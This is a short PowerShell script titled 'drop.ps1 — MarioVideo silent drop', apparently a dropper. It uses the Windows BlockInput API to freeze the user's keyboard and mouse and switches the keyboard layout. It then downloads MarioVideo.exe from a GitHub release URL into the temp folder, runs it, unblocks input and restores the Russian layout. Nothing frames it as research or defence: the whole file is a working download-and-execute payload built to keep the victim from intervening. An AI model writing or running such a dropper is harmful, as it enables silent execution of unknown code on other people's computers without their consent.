# drop.ps1 — MarioVideo silent drop
# Blocks all input, switches to EN layout, downloads and runs, unlocks, restores RU.

# --- Load native APIs ---
$user32 = @"
using System;
using System.Runtime.InteropServices;
public class U32 {
    [DllImport("user32.dll")]
    public static extern bool BlockInput(bool fBlock);
    [DllImport("user32.dll")]
    public static extern IntPtr LoadKeyboardLayout(string kld, uint flags);
}
"@
Add-Type -TypeDefinition $user32 -Language CSharp

# --- Switch to English (US) layout ---
# 0x00000409 = English (United States)
[U32]::LoadKeyboardLayout("00000409", 1)

# --- Block ALL input (keyboard + mouse) ---
[U32]::BlockInput($true)

# --- Download MarioVideo.exe ---
$exeUrl = "https://github.com/Artvry1/MarioVideo/releases/download/v1.0.0/MarioVideo.exe"
$exePath = "$env:TEMP\MarioVideo.exe"
Invoke-WebRequest -Uri $exeUrl -OutFile $exePath -UseBasicParsing

# --- Launch it ---
Start-Process -FilePath $exePath

# --- Wait for the process to spawn ---
Start-Sleep -Seconds 2

# --- Unblock input ---
[U32]::BlockInput($false)

# --- Restore Russian layout ---
# 0x00000419 = Russian
[U32]::LoadKeyboardLayout("00000419", 1)